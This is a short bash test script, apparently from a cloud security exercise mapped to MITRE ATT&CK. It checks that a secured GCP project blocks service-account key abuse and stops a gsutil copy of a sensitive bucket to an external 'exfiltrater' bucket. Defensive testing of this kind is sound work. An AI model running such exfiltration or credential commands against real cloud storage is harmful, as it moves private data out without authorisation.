#!/usr/bin/env bash
source "$(dirname "$0")/common.sh"

# Scenario 3b (secure project) — the same exfiltration attempt. 3b._secure.sh
# placed the project in a VPC Service Controls perimeter that restricts
# storage.googleapis.com, so copies to buckets outside the perimeter fail.

PROJECT_ID="${PROJECT_SECURE:-mitre-secure}"
run_gcloud config set project "$PROJECT_ID"

# Scenario 1b proved no service account key exists to steal.
export MITRE_TECHNIQUE="T1078.004"
expect_blocked "authenticate with a service account key" \
    run_gcloud auth activate-service-account --key-file key2.json

# Assume an insider credential instead: discovery inside the perimeter works...
export MITRE_TECHNIQUE="T1530"
expect_allowed "list sensitive bucket contents from inside the perimeter" \
    run_gsutil ls gs://"${PROJECT_ID}"-sensitive-ab16/

# ...but data cannot leave it.
export MITRE_TECHNIQUE="T1537"
expect_blocked "copy sensitive bucket to external bucket (VPC Service Controls)" \
    run_gsutil -m cp -R gs://"${PROJECT_ID}"-sensitive-ab16/ gs://exfiltrater-gcs

finish_controls
